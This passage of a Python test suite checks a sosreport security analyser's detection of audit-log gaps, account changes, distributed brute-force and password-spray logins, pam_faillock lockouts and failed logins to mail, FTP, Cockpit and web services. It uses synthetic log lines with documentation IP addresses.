    check("6. bounded: at most KEYS_MAX keys with KEY_TOP_MAX programs and login uids each; the events of the keys past them are counted", len(scan["keys"]) == 3 and all(len(k["exe"]) <= 2 and len(k["auid"]) <= 2 for k in scan["keys"].values()) and scan["keys_left"] == 140
          and (sec_selinux.KEYS_MAX, sec_selinux.KEY_TOP_MAX, sec_selinux.COMMAND_MAX) == (200, 50, 4096), (len(scan["keys"]), scan["keys_left"]))

    print("A15: gaps in the audit trail")
    end_systemd = f"type=DAEMON_END msg=audit({T0}.1:1): op=terminate auid=0 uid=0 ses={UNSET} pid=1 subj=system_u:system_r:init_t:s0 res=success"
    end_user = f"type=DAEMON_END msg=audit({T0 + 10}.1:2): op=terminate auid=1000 uid=0 ses=4 pid=4242 subj=unconfined_t res=success"
    start = f"type=DAEMON_START msg=audit({T0 + 20}.1:3): op=start ver=3.1.2 format=enriched kernel=5.14.0 auid={UNSET} pid=701 uid=0 ses={UNSET} subj=system_u:system_r:auditd_t:s0 res=success"
    A = audit("a15", [end_systemd, start, end_user, start], {"etc/passwd": PASSWD, "sos_commands/auditd/auditctl_-s": "enabled 1\npid 701\nlost 0\nbacklog 0\nbacklog_limit 8192\n"})
    check("7. the daemon ended by a signal from pid 4242 of a login session is listed (Medium); the stop by systemd (pid 1) is counted in the note",
          names(A["A15"]) == ["DAEMON_END"] and A["A15"]["severity"] == "Medium" and "sent by pid 4242, login uid 1000 (user); 2026-10-12 03:05:10 UTC" in whats(A["A15"])
          and "the audit daemon started 2 times and was stopped by systemd once" in A["A15"]["note"], A["A15"])
    dmesg = "[   12.000001] audit: type=1400 audit(1791774300.1:5): avc:  denied\n[  812.100000] audit: audit_backlog=8193 > audit_backlog_limit=8192\n[  812.100010] audit: audit_lost=77 audit_rate_limit=0 audit_backlog_limit=8192\n[  812.100020] audit: backlog limit exceeded\n[  813.000000] audit: backlog limit exceeded\n"
    A = audit("a15-lost", [end_systemd, start], {"sos_commands/auditd/auditctl_-s": "enabled 1\npid 701\nlost 77\nbacklog 3\nbacklog_limit 8192\n", "sos_commands/kernel/dmesg": dmesg})
    check("7. records were only lost - the counter of auditctl -s and the kernel's own messages in dmesg: listed, Low",
          names(A["A15"]) == ["lost 77", "audit_backlog over its limit", "audit_lost", "backlog limit exceeded"] and A["A15"]["severity"] == "Low" and "the kernel said so 2 times" in A["A15"]["items"][3]["what"]
          and "lost 77, backlog 3 of 8192" in A["A15"]["note"] and "sos_commands/kernel/dmesg: 4 times about lost audit records" in A["A15"]["note"], A["A15"])
    A = audit("a15-abort", [f"type=DAEMON_ABORT msg=audit({T0}.1:1): op=error-halt auid={UNSET} pid=701 res=failed"])
    check("7. an abort of the daemon: Medium", names(A["A15"]) == ["DAEMON_ABORT"] and A["A15"]["severity"] == "Medium" and "(error-halt)" in whats(A["A15"]), A["A15"])
    A = audit("a15-clean", [end_systemd, start], {"sos_commands/auditd/auditctl_-s": "enabled 1\npid 701\nlost 0\n", "sos_commands/kernel/dmesg": "[    1.0] audit: initializing netlink subsys (disabled)\n"})
    check("7. only stops by systemd, nothing lost, an ordinary audit line in dmesg: a pass", A["A15"]["verdict"] == "pass" and "no message about lost audit records" in A["A15"]["note"], A["A15"])
    E = by_id(sec_selinux.evaluate(fresh("a15-status-only", {"sos_commands/auditd/auditctl_-s": "enabled 1\npid 701\nlost 5\n"})))
    check("7. without the audit log the counter alone is judged, and the note says the log is not there; A11-A14 are not judged", names(E["A15"]) == ["lost 5"] and "the audit log is not in the report" in E["A15"]["note"]
          and all(E[c]["verdict"] == "missing" and E[c]["what"] == "No audit log in this sosreport" for c in ("A11", "A12", "A13", "A14")), E["A15"])
    E = by_id(sec_selinux.evaluate(fresh("a15-nothing")))
    check("7. no audit log, no audit status and no kernel log: not judged, and the three places are named", E["A15"]["verdict"] == "missing" and E["A15"]["looked"] == ["var/log/audit/audit.log*", "sos_commands/auditd/auditctl_-s", "sos_commands/kernel/dmesg"], E["A15"])
    E = by_id(sec_selinux.evaluate(fresh("a15-ausearch", {"sos_commands/auditd/ausearch_-i_--input-logs_-m_avc_user_avc_fanotify_-ts_today": "type=AVC msg=audit(10/12/2026 03:05:00.1:1) : avc:  denied  { read } for  pid=1 comm=httpd scontext=system_u:system_r:httpd_t:s0 tcontext=system_u:object_r:etc_t:s0 tclass=file\n"})))
    check("7. sos's ausearch capture stands in for the denials only: A11-A14 are not judged from it", all(E[c]["verdict"] == "missing" and "ausearch" in E[c]["what"] for c in ("A11", "A12", "A13", "A14")) and E["A2"]["verdict"] == "violation", {c: E[c]["verdict"] for c in E})

    print("L6: two sources")
    recs = [ms._acct(T0, 1, "ADD_USER", "add-user", 1000, "/usr/sbin/useradd", acct="newacct"), ms._acct(T0 + 1, 2, "USER_MGMT", "add-user-to-group", 1000, "/usr/sbin/usermod", acct="newacct", grp="wheel"),
            ms._acct(T0 + 2, 3, "ADD_GROUP", "add-group", 1000, "/usr/sbin/groupadd", acct="newgroup"), ms._acct(T0 + 3, 4, "DEL_USER", "delete-user", 1000, "/usr/sbin/userdel", ident=1005),
            ms._acct(T0 + 4, 5, "USER_MGMT", "changing-shell", 0, "/usr/sbin/usermod", acct="svcuser").replace("res=success", "res=failed"),
            ms._acct(T0 + 5, 6, "USER_MGMT", "changing-uid", UNSET, "/usr/sbin/usermod", acct="x").replace('acct="x"', "acct=" + "odd name".encode().hex().upper()),
            f"type=USER_ROLE_CHANGE msg=audit({T0 + 6}.1:7): pid=1 uid=0 auid=1000 ses=1 msg='pam: default-context=unconfined_u:unconfined_r:unconfined_t:s0 selected-context=unconfined_u:unconfined_r:unconfined_t:s0 exe=\"/usr/sbin/sshd\" hostname=192.0.2.77 addr=192.0.2.77 terminal=ssh res=success'"]
    L = logins("l6-audit", {AUDIT: "\n".join(recs) + "\n", "etc/passwd": PASSWD})
    l6 = L["L6"]["items"]
    check("8. the audit log alone is enough: the account and its group membership (wheel: High), the group, the removed account by its UID, a refused change, a name written in hex; USER_ROLE_CHANGE (every login) is not read",
          [(i["kind"], i["name"]) for i in l6] == [("Account", "newacct"), ("Group", "newgroup"), ("Account", "UID 1005"), ("Account", "svcuser"), ("Account", "odd name")] and L["L6"]["severity"] == "High"
          and l6[0]["what"] == "in the audit log: add-user, add-user-to-group (to wheel), by login uid 1000 (user); 2026-10-12 03:05:00 to 2026-10-12 03:05:01 UTC" and l6[3]["what"].startswith("in the audit log: only refused attempts, 1 refused")
          and "no login uid" in l6[4]["what"] and L["L6"]["note"].endswith("6 account records of var/log/audit/audit.log; no authentication log in the report: only the audit log was read"), l6)
    sec = secure([f"Oct 12 03:05:00 {HOST} useradd[1]: new user: name=newacct, UID=1005, GID=1005, home=/srv/newacct, shell=/bin/bash, from=/dev/pts/0", f"Oct 12 03:05:01 {HOST} usermod[2]: add 'newacct' to group 'wheel'"])
    L = logins("l6-both", {AUDIT: "\n".join(recs[:2]) + "\n", SECURE: sec, "etc/passwd": PASSWD})
    check("8. both logs hold the change: two lines as before, the first with what the audit log adds - not four", len(L["L6"]["items"]) == 2 and L["L6"]["total"] == 2 and "the audit log has it too: add-user, add-user-to-group (to wheel), by login uid 1000 (user)" in L["L6"]["items"][0]["what"]
          and L["L6"]["items"][1]["what"] == "added to the group wheel at Oct 12 03:05:01" and L["L6"]["severity"] == "High", L["L6"])
    L = logins("l6-secure", {SECURE: sec})
    check("8. the secure log alone, as before, and the note says the audit log is not there", names(L["L6"]) == ["newacct", "newacct"] and L["L6"]["note"].endswith("no audit log in the report: only the authentication log was read"), L["L6"])
    L = logins("l6-neither", {"etc/passwd": PASSWD})
    check("8. neither log: not judged, and both are named", L["L6"]["verdict"] == "missing" and "var/log/secure*" in L["L6"]["looked"] and "var/log/audit/audit.log*" in L["L6"]["looked"], L["L6"])
    L = logins("l6-none", {AUDIT: "\n".join(plain) + "\n", SECURE: secure([f"Oct 12 03:05:00 {HOST} sshd[1]: Accepted publickey for user from 192.0.2.77 port 1 ssh2"])})
    check("8. both logs without a change: a pass", L["L6"]["verdict"] == "pass" and L["L6"]["note"].startswith("no account or group change in "), L["L6"])

    print("L11: one account from many addresses")
    def spread(addresses, each, user="deploy", invalid=False):
        return [line for i in range(addresses) for line in failed(user, f"203.0.113.{10 + i}", each, invalid=invalid, minute=i % 60)]
    L = logins("l11", {SECURE: secure(spread(5, 4)), "etc/passwd": PASSWD})
    check("9. 20 failures on one account from 5 addresses with 4 each: listed (Medium), and L1 lists none of the addresses", names(L["L11"]) == ["deploy"] and L["L11"]["severity"] == "Medium" and L["L1"]["verdict"] == "pass"
          and L["L11"]["items"][0]["what"] == "20 failed logins from 5 addresses, none of them with 20 or more failures of its own (at most 4 from one)", L["L11"])
    check("9. below either threshold: 4 addresses (25 failures), or 19 failures from 19 addresses - not listed",
          logins("l11-4", {SECURE: secure(spread(4, 5) + failed("deploy", "203.0.113.10", 5, minute=30))})["L11"]["verdict"] == "pass" and logins("l11-19", {SECURE: secure(spread(19, 1))})["L11"]["verdict"] == "pass")
    L = logins("l11-loud", {SECURE: secure(spread(4, 4) + failed("deploy", "198.51.100.9", 30, minute=40))})
    check("9. an address L1 lists is left out: 4 quiet addresses beside one with 30 failures are L1's finding, not this one", L["L11"]["verdict"] == "pass" and names(L["L1"]) == ["198.51.100.9"], (L["L11"], names(L["L1"])))
    L = logins("l11-invalid", {SECURE: secure(spread(6, 4, user="admin", invalid=True))})
    check("9. a name sshd calls an invalid user: listed, said, and Low", names(L["L11"]) == ["admin"] and L["L11"]["severity"] == "Low" and "sshd calls it an invalid user: no such account" in whats(L["L11"]), L["L11"])
    keyonly = [f"Oct 12 05:{i:02d}:{j:02d} {HOST} sshd[{i * 10 + j}]: Connection closed by authenticating user deploy 203.0.113.{10 + i} port {4000 + j} [preauth]" for i in range(5) for j in range(4)]
    check("9. a key-only server logs no 'Failed': the closed pre-authentication connections count", names(logins("l11-preauth", {SECURE: secure(keyonly)})["L11"]) == ["deploy"])
    old = (sec_logins.DIST_ACCOUNTS_MAX, sec_logins.DIST_ADDRS_MAX)
    sec_logins.DIST_ACCOUNTS_MAX, sec_logins.DIST_ADDRS_MAX = 2, 6
    try:
        lines = spread(10, 3) + spread(3, 1, user="b") + spread(3, 1, user="c") + spread(3, 1, user="d")
        root = fresh("l11-bounded", {SECURE: secure(lines)})
        scan = sec_logins._scan(sc.Report(root), [SECURE])
        L = by_id(sec_logins.evaluate(root))
    finally:
        sec_logins.DIST_ACCOUNTS_MAX, sec_logins.DIST_ADDRS_MAX = old
    check("9. bounded: at most DIST_ADDRS_MAX addresses are kept for an account - the rest is counted and said ('or more') - and DIST_ACCOUNTS_MAX accounts",
          len(scan["by_account"]["deploy"]["addrs"]) == 6 and scan["by_account"]["deploy"]["more"] == 12 and scan["by_account_left"] == 6 and L["L11"]["items"][0]["what"].startswith("30 failed logins from 6 or more addresses")
          and (sec_logins.DIST_FAILURES, sec_logins.DIST_ADDRESSES, sec_logins.DIST_ACCOUNTS_MAX, sec_logins.DIST_ADDRS_MAX) == (20, 5, 5000, 64), (scan["by_account"], L["L11"]))

    print("L12: one address, many accounts")
    def spray(n, addr="198.51.100.150", known=()):
        return [line for i in range(n) for line in failed(known[i] if i < len(known) else f"name{i}", addr, 1, invalid=i >= len(known), minute=i % 60)]
    L = logins("l12", {SECURE: secure(spray(10, known=("root", "user"))), "etc/passwd": PASSWD})
    check("10. 10 names from one address, one attempt each: listed (Medium), with how many are accounts of this host; L1 does not list it, and no name is shown",
          names(L["L12"]) == ["198.51.100.150"] and L["L12"]["items"][0]["what"] == "tried 10 accounts, 2 of them accounts of this host; 10 failed logins in all" and L["L12"]["severity"] == "Medium" and L["L1"]["verdict"] == "pass"
          and "name3" not in json.dumps(L["L12"]), L["L12"])
    check("10. 9 names: not listed", logins("l12-9", {SECURE: secure(spray(9))})["L12"]["verdict"] == "pass")
    L = logins("l12-unknown", {SECURE: secure(spray(12)), "etc/passwd": PASSWD})
    check("10. not one of the names is an account of this host: Low; without /etc/passwd that is not known and it stays Medium", L["L12"]["severity"] == "Low" and "0 of them accounts of this host" in whats(L["L12"])
          and logins("l12-nopasswd", {SECURE: secure(spray(12))})["L12"]["severity"] == "Medium" and "accounts of this host" not in whats(logins("l12-nopasswd2", {SECURE: secure(spray(12))})["L12"]), L["L12"])
    invalid_only = [f"Oct 12 05:00:{i:02d} {HOST} sshd[{i}]: Invalid user name{i} from 198.51.100.151 port {5000 + i}" for i in range(11)]
    check("10. 'Invalid user' lines alone (a key-only server) name the accounts too", names(logins("l12-invalid", {SECURE: secure(invalid_only)})["L12"]) == ["198.51.100.151"])
    L = logins("l12-loud", {SECURE: secure(spray(30))})
    check("10. an address with 20 or more failures is L1's too, and the line says so", names(L["L1"]) == ["198.51.100.150"] and "30 failed logins in all (L1 lists it too)" in whats(L["L12"]), L["L12"])
    old = (sec_logins.SPRAY_ADDRS_MAX, sec_logins.SPRAY_NAMES_MAX)
    sec_logins.SPRAY_ADDRS_MAX, sec_logins.SPRAY_NAMES_MAX = 2, 12
    try:
        root = fresh("l12-bounded", {SECURE: secure(spray(40) + spray(3, addr="198.51.100.2") + spray(11, addr="198.51.100.3"))})
        scan = sec_logins._scan(sc.Report(root), [SECURE])
        L = by_id(sec_logins.evaluate(root))
    finally:
        sec_logins.SPRAY_ADDRS_MAX, sec_logins.SPRAY_NAMES_MAX = old
    check("10. bounded: at most SPRAY_NAMES_MAX names are counted for an address ('or more') and SPRAY_ADDRS_MAX addresses; what leaves the scan is two numbers per address, no name",
          scan["tried"] == {"198.51.100.150": (12, 0)} and scan["tried_left"] == 11 and "tried 12 or more accounts" in whats(L["L12"]) and "not counted" in L["L12"]["note"]
          and (sec_logins.SPRAY_ACCOUNTS, sec_logins.SPRAY_ADDRS_MAX, sec_logins.SPRAY_NAMES_MAX) == (10, 5000, 64), scan["tried"])

    print("L13: accounts locked by pam_faillock")
    HEAD = f"{'When':<19} {'Type':<5} {'Source':<48} {'Valid':<5}\n"
    def rows(n, source="203.0.113.5", valid="V", kind="RHOST"):
        return "".join(f"2026-10-12 05:15:{i:02d} {kind:<5} {source:<52.52} {valid}\n" for i in range(n))
    STACK = "auth        required      pam_faillock.so preauth silent\nauth        sufficient    pam_unix.so\n"
    out = "deploy:\n" + HEAD + rows(3) + "user:\n" + HEAD + rows(2) + "root:\n" + HEAD + rows(6) + "stale:\n" + HEAD + rows(5, valid="I") + "console:\n" + HEAD + rows(3, source="/dev/tty1", kind="TTY")
    L = logins("l13", {sec_logins.FAILLOCK: out, "etc/pam.d/system-auth": STACK})
    check("11. `faillock`: three failures that still count reach the default deny of 3 - locked, with the sources; two do not; failures that no longer count (I) do not; root is not locked without even_deny_root; a console's failures count too",
          names(L["L13"]) == ["deploy", "console"] and L["L13"]["items"][0]["what"] == "3 failures that still count in `faillock` (deny = 3): locked when sos ran unless the unlock time had passed since the last, 2026-10-12 05:15:02; from 203.0.113.5"
          and "from /dev/tty1" in L["L13"]["items"][1]["what"] and L["L13"]["severity"] == "Low" and L["L13"]["note"] == "5 accounts with failures in sos_commands/pam/faillock, deny = 3; no authentication log in the report: only `faillock` was read", L["L13"])
    L = logins("l13-conf", {sec_logins.FAILLOCK: out, "etc/pam.d/system-auth": STACK, "etc/security/faillock.conf": "# deny = 9\ndeny = 5\neven_deny_root\nunlock_time = 900\n"})
    check("11. deny and even_deny_root of etc/security/faillock.conf: with deny = 5 only root's six failures lock, and root is locked", names(L["L13"]) == ["root"] and "(deny = 5)" in whats(L["L13"]), L["L13"])
    L = logins("l13-arg", {sec_logins.FAILLOCK: out, "etc/pam.d/password-auth": "auth required pam_faillock.so preauth deny=2 even_deny_root\n"})
    check("11. deny on the PAM line: with deny=2 the account with two failures is locked too", names(L["L13"]) == ["root", "deploy", "console", "user"], names(L["L13"]))
    lock_lines = [f"Oct 12 05:16:05 {HOST} sshd[1]: pam_faillock(sshd:auth): Consecutive login failures for user deploy account temporarily locked",
                  f"Oct 12 05:16:40 {HOST} sshd[2]: pam_faillock(sshd:auth): User deploy is temporarily locked out due to 3 consecutive failed login attempts",
                  f"Oct 12 05:20:00 {HOST} login[3]: pam_faillock(login:auth): Consecutive login failures for user operator account temporarily locked"]
    L = logins("l13-log", {SECURE: secure(lock_lines), "etc/pam.d/system-auth": STACK})
    check("11. the log's lines alone - both of pam_faillock's, from any service: listed, and the note says `faillock` is not in the report",
          names(L["L13"]) == ["deploy", "operator"] and L["L13"]["items"][0]["what"] == "locked 1 time in the log (sshd), the last line at Oct 12 05:16:40" and "(login)" in L["L13"]["items"][1]["what"]
          and L["L13"]["note"].startswith("`faillock` is not in the report (sos_commands/pam/faillock: sos's pam plugin): only the log's lines were read"), L["L13"])
    L = logins("l13-unlocked", {SECURE: secure(lock_lines[:1]), sec_logins.FAILLOCK: "user:\n" + HEAD, "etc/pam.d/system-auth": STACK})
    check("11. locked in the log and without failures in `faillock`: listed as not locked any more", "not locked any more in `faillock`" in whats(L["L13"]), L["L13"])
    L = logins("l13-na", {SECURE: secure(failed("user", "192.0.2.77", 2)), "etc/pam.d/system-auth": "auth sufficient pam_unix.so\n", "etc/pam.d/sshd": "auth substack password-auth\n"})
    check("11. pam_faillock in no file of etc/pam.d and no lock anywhere: the check does not apply, and points to S11", L["L13"]["verdict"] == "na" and "S11" in L["L13"]["note"], L["L13"])
    L = logins("l13-pass", {sec_logins.FAILLOCK: "user:\n" + HEAD + rows(1), "etc/pam.d/system-auth": STACK, SECURE: secure(failed("user", "192.0.2.77", 1))})
    check("11. pam_faillock in the stack and nobody at the limit: a pass", L["L13"]["verdict"] == "pass" and L["L13"]["note"].startswith("1 account with failures in sos_commands/pam/faillock, deny = 3; "), L["L13"])
    L = logins("l13-missing", {"etc/pam.d/system-auth": STACK})
    check("11. neither `faillock` nor a log: not judged, and the capture is named", L["L13"]["verdict"] == "missing" and L["L13"]["looked"][0] == "sos_commands/pam/faillock" and "var/log/secure*" in L["L13"]["looked"], L["L13"])

    print("L14: services other than sshd")
    RPMS = "dovecot-2.3.16-11.el9.x86_64                                Thu 08 Oct 2026\npostfix-3.5.25-1.el9.x86_64                                 Thu 08 Oct 2026\nvsftpd-3.0.5-6.el9.x86_64                                   Thu 08 Oct 2026\ncockpit-ws-311.2-1.el9.x86_64                               Thu 08 Oct 2026\n"
    more = f"Oct 12 06:01:00 {HOST} vsftpd[9]: pam_unix(vsftpd:auth): 4 more authentication failures; logname= uid=0 euid=0 tty=ftp ruser=ftpuser rhost=198.51.100.31"
    sec = secure(pam_failure("cockpit", "203.0.113.30", 20, program="cockpit-session") + pam_failure("vsftpd", "198.51.100.31", 16) + [more] + pam_failure("cockpit", "192.0.2.78", 19, program="cockpit-session")
                 + pam_failure("sshd", "203.0.113.40", 50) + pam_failure("sudo", "203.0.113.41", 50) + pam_failure("dovecot", "203.0.113.32", 30, program="auth"))
    L = logins("l14-pam", {SECURE: sec, "installed-rpms": RPMS})
    check("12. PAM's lines of the secure log: 20 failures to cockpit and 16 + '4 more' to vsftpd are listed with the service as the kind; 19 are not; sshd's (L1) and sudo's (L10) are not counted; dovecot's PAM service is one too",
          [(i["kind"], i["name"], i["what"]) for i in L["L14"]["items"]] == [("dovecot", "203.0.113.32", "30 failed logins to dovecot"), ("cockpit", "203.0.113.30", "20 failed logins to cockpit"), ("vsftpd", "198.51.100.31", "20 failed logins to vsftpd")]
          and L["L14"]["severity"] == "Medium" and "not judged: dovecot (the mail log is not in the report); postfix (the mail log is not in the report)" in L["L14"]["note"], L["L14"])
    def dovecot(addr, n, attempts=1, form="2.3"):
        text = "Disconnected (auth failed, {a} attempts in 9 secs)" if form == "2.3" else "Login aborted: Connection closed (auth failed, {a} attempts in 9 secs) (auth_failed)"
        return [f"Oct 12 05:50:{i % 60:02d} {HOST} dovecot[10]: imap-login: " + text.format(a=attempts) + f": user=<info>, method=PLAIN, rip={addr}, lip=192.0.2.10, TLS, session=<s{i}>" for i in range(n)]
    def postfix(addr, n, new=True):
        return [f"Oct 12 05:55:{i % 60:02d} {HOST} postfix/smtpd[{i}]: warning: unknown[{addr}]: SASL LOGIN authentication failed: UGFzc3dvcmQ6" + (", sasl_username=info" if new else "") for i in range(n)]
    mail = secure(dovecot("203.0.113.32", 7, attempts=3) + dovecot("203.0.113.35", 5, attempts=4, form="2.4") + dovecot("192.0.2.78", 19) + postfix("203.0.113.33", 12) + postfix("203.0.113.33", 8, new=False) + postfix("2001:db8::33", 20) + postfix("192.0.2.78", 19)
                  + [f"Oct 12 05:59:00 {HOST} postfix/smtpd[1]: connect from mail.example.net[192.0.2.25]", f"Oct 12 05:59:01 {HOST} dovecot[10]: imap-login: Login: user=<user>, method=PLAIN, rip=192.0.2.78, lip=192.0.2.10"])
    L = logins("l14-mail", {"var/log/maillog": mail, "installed-rpms": RPMS})
    check("12. the mail log: Dovecot's attempts are added up (both the 2.3 and the newer wording), Postfix's SASL failures with and without the user name and from an IPv6 address; 19 are not listed; the secure log's services are named as not judged",
          sorted((i["kind"], i["name"], i["what"]) for i in L["L14"]["items"]) == [("dovecot", "203.0.113.32", "21 failed logins to dovecot"), ("dovecot", "203.0.113.35", "20 failed logins to dovecot"), ("postfix", "2001:db8::33", "20 failed logins to postfix"),
                                                                                  ("postfix", "203.0.113.33", "20 failed logins to postfix")]
          and L["L14"]["items"][0]["where"] == "var/log/maillog" and "judged: dovecot, postfix" in L["L14"]["note"] and "vsftpd (the authentication log is not in the report); cockpit (the authentication log is not in the report)" in L["L14"]["note"], L["L14"])
    L = logins("l14-once", {"var/log/maillog": secure(dovecot("203.0.113.32", 25)), SECURE: secure(pam_failure("dovecot", "203.0.113.32", 22, program="auth")), "installed-rpms": RPMS})
    check("12. a service both logs show is counted once, by the larger number - not added up", [(i["name"], i["what"]) for i in L["L14"]["items"]] == [("203.0.113.32", "25 failed logins to dovecot")], L["L14"])
    journal = secure(dovecot("203.0.113.32", 20) + postfix("203.0.113.33", 20) + pam_failure("cockpit", "203.0.113.30", 20, program="cockpit-session"))
    L = logins("l14-journal", {"sos_commands/logs/journalctl_--no-pager": journal, "installed-rpms": RPMS})
    check("12. a host that logs to the journal only: the same lines are read from it in the pass the logins use, and every service is judged", sorted(i["kind"] for i in L["L14"]["items"]) == ["cockpit", "dovecot", "postfix"]
          and L["L14"]["note"].startswith("judged: dovecot, postfix, vsftpd, cockpit") and "not judged" not in L["L14"]["note"], L["L14"])
    web_log = access("203.0.113.34", "03:25", ["401"] * 18 + ["403"] * 2 + ["200"]) + access("203.0.113.36", "03:26", ["401"] * 19) + access("203.0.113.36", "03:27", ["401"] * 19) + access("10.0.0.7", "03:28", ["403"] * 25)
    L = logins("l14-web", {"var/log/httpd/access_log": "\n".join(web_log) + "\n", "etc/httpd/conf/httpd.conf": "Listen 80\n"})
    check("12. the web access log: 20 answers 401 or 403 to one address in one minute are listed with both counts and the minute; 19 a minute over two minutes are not; a private address is listed and said to be one; no URL",
          [(i["kind"], i["name"]) for i in L["L14"]["items"]] == [("web server", "10.0.0.7"), ("web server", "203.0.113.34")] and L["L14"]["items"][1]["what"] == "1 minute with 20 or more refused requests: 18 answers 401 and 2 answers 403; 12/Oct/2026:03:25"
          and "a private address" in L["L14"]["items"][0]["what"] and SECRET not in json.dumps(L["L14"]) and "/login" not in json.dumps(L["L14"]) and L["L14"]["note"] == "judged: the web server", L["L14"])
    W = by_id(sec_web.evaluate(os.path.join(WORK, "l14-web")))
    check("12. W1 and W2 of the same scan are as before: the refused logins are no burst of paths", W["W2"]["verdict"] == "pass" and W["W1"]["verdict"] == "pass" and sec_web.AUTH_BURST == 20 and sec_logins.SERVICE_FAILURES == 20, W)
    L = logins("l14-pass", {SECURE: secure(pam_failure("cockpit", "192.0.2.78", 3, program="cockpit-session")), "var/log/maillog": secure(dovecot("192.0.2.78", 2)), "installed-rpms": RPMS})
    check("12. the services' logs are there and nobody reaches 20: a pass that names what was judged", L["L14"]["verdict"] == "pass" and L["L14"]["note"] == "judged: dovecot, postfix, vsftpd, cockpit; 5 failed logins to other services than sshd in the logs", L["L14"])
    L = logins("l14-na", {"installed-rpms": "bash-5.1.8-9.el9.x86_64    Thu 08 Oct 2026\ncockpit-bridge-311-1.el9.x86_64    Thu 08 Oct 2026\n", SECURE: secure(failed("user", "192.0.2.77", 1))})
    check("12. the package list shows none of the services: the check does not apply", L["L14"]["verdict"] == "na" and "none of dovecot, postfix, vsftpd, cockpit or a web server" in L["L14"]["note"], L["L14"])
    L = logins("l14-nolog", {"installed-rpms": RPMS, "etc/nginx/nginx.conf": "events {}\n"})
    check("12. the services are installed and not one of their logs is in the report: not judged - never a pass - and the logs are named",
          L["L14"]["verdict"] == "missing" and L["L14"]["what"] == "No log of dovecot, postfix, vsftpd, cockpit, nginx in this sosreport" and {"var/log/secure*", "var/log/maillog*", "var/log/nginx/access.log"} <= set(L["L14"]["looked"]), L["L14"])
    L = logins("l14-nothing", {"etc/passwd": PASSWD})
    check("12. no package list and no log: not judged - not 'not applicable'", L["L14"]["verdict"] == "missing" and "installed-rpms" in L["L14"]["looked"], L["L14"])
    L = logins("l14-dirs", {"etc/vsftpd/vsftpd.conf": "local_enable=YES\n", "etc/pam.d/cockpit": "auth substack password-auth\n", SECURE: secure(failed("user", "192.0.2.77", 1))})
    check("12. without a package list the directories sos's plugins copy say what is installed", L["L14"]["verdict"] == "pass" and L["L14"]["note"] == "judged: vsftpd, cockpit", L["L14"])

    print("cost")
    mock_sosreport.build(planted)
    sc._SCANS.clear()
    reads = {}
    real_lines = sc.Report.lines

    def counting(self, rel):
        reads[rel] = reads.get(rel, 0) + 1
        return real_lines(self, rel)
    sc.Report.lines = counting
    try:
        sec_logins.evaluate(planted)
        sec_selinux.evaluate(planted)
        sec_web.evaluate(planted)
        sec_checks.evaluate(planted)
        security.parse(planted)
    finally:
        sc.Report.lines = real_lines
    logs = {rel: n for rel, n in reads.items() if rel.startswith("var/log/") and rel != "var/log/cron"}       # the cron log is Scheduled Jobs' own
    check("13. every page and the group page evaluated: the audit log, the secure log, the mail log and each access log were read once - no second pass for the new checks",
          logs == {SECURE: 1, AUDIT: 1, "var/log/maillog": 1, "var/log/httpd/access_log": 1, "var/log/httpd/ssl_access_log": 1, "var/log/nginx/access.log": 1} and sorted({k[0] for k in sc._SCANS}) == ["audit", "auth", "lsof-txt", "mail", "weblog"], logs)
    big = [line for i in range(3000) for line in ms._execve(T0 + i, 1000 + i, ["/usr/bin/example", "--job", str(i)], "/usr/bin/example", 0, 1000, "(null)")]
    old = (sec_selinux.WHY_CACHE_MAX, sec_selinux.TRACK_MAX)
    sec_selinux.WHY_CACHE_MAX, sec_selinux.TRACK_MAX = 50, 4
    try:
        hot = [line for i in range(30) for line in ms._execve(T0 + i, 9000 + i, [f"/tmp/run{i}", "x"], f"/tmp/run{i}", 0, 1000, "(null)")]
        scan = sec_selinux._scan(sc.Report(fresh("a11-bounded", {AUDIT: "\n".join(big + hot) + "\n"})), [AUDIT])
    finally:
        sec_selinux.WHY_CACHE_MAX, sec_selinux.TRACK_MAX = old
    check("13. bounded: 3,030 distinct commands leave the listed ones only - at most TRACK_MAX, the rest counted - and no command line is in what the scan keeps",
          scan["execve"] == 3030 and len(scan["commands"]) == 4 and scan["commands_left"] == 26 and "--job" not in json.dumps({str(k): v for k, v in scan["commands"].items()}) and "why_of" not in scan, (scan["execve"], len(scan["commands"]), scan["commands_left"]))

    print("the pages")
    c = client()
    code, body = post(c, "/load_tab", planted, "security", "sec_selinux")
    html = body.get("html", "")
    check("14. SELinux & Audit renders through /load_tab with the five checks and their Findings lines; no command line and no secret",
          code == 200 and all(f'"{cid}"' in html for cid in ("A11", "A12", "A13", "A14", "A15")) and "A11 Suspicious command in the audit log: 4 found" in html and "High, Jacarium (CIS 6.3.3.2 · T1059.004, T1548.003): sh, bash, agent.py" in html
          and "A14 Events recorded under the audit rules" in html and SECRET not in html and "x.sh" not in html, code)
    code, body = post(c, "/load_tab", planted, "security", "sec_logins")
    html = body.get("html", "")
    check("14. Logins & Accounts renders with L11-L14; none of the tried names and no URL",
          code == 200 and all(f'"{cid}"' in html for cid in ("L11", "L12", "L13", "L14")) and "L11 One account attacked from many addresses: 1 found" in html and "L14 Many failed logins to a service other than SSH from one address: 5 found" in html
          and SECRET not in html and "jenkins" not in html and "/account/login" not in html, code)
    code, body = post(c, "/get_tab_data", planted, "security", "sec_logins")
    check("14. /get_tab_data answers for the page without the planted value", code == 200 and SECRET not in json.dumps(body) and "L14" in json.dumps(body), code)
    sp = sec_selinux.parse(planted)[""]
    check("14. a row: the source Jacarium, the reference, the severity as judged (A12 Medium on this report); A14 is an Info row without a reference",
          sp["A12"]["_row"] == {"check": "Kernel module loaded from a login session or with insmod", "source": "Jacarium", "reference": "CIS 6.3.3.19 · T1547.006, T1014", "severity": "Medium", "found": 2, "area": "SELinux & Audit"}
          and sp["A14"]["_row"]["reference"] == "-" and sp["A14"]["_row"]["severity"] == "Info" and sp["A14"]["_state"]["text"] == "Violation", sp["A12"]["_row"])
    allp = sec_checks.parse(planted)[""]
    acts = {cid: [(x["label"], x["tab"], x["sub_tab"], x["query"]) for x in allp[cid]["_detail"]["actions"]] for cid in NEW + ("L6",)}
    check("14. the buttons on Security Checks: the check's own page first, then the audit log (audit.log and its rotations) searched for the bare record type (A11-A15, L6), the secure log (L6, L11, L12), S11 and the secure log (L13), Web Access Logs, the secure log and the mail log (L14); each falls back to the viewer's default",
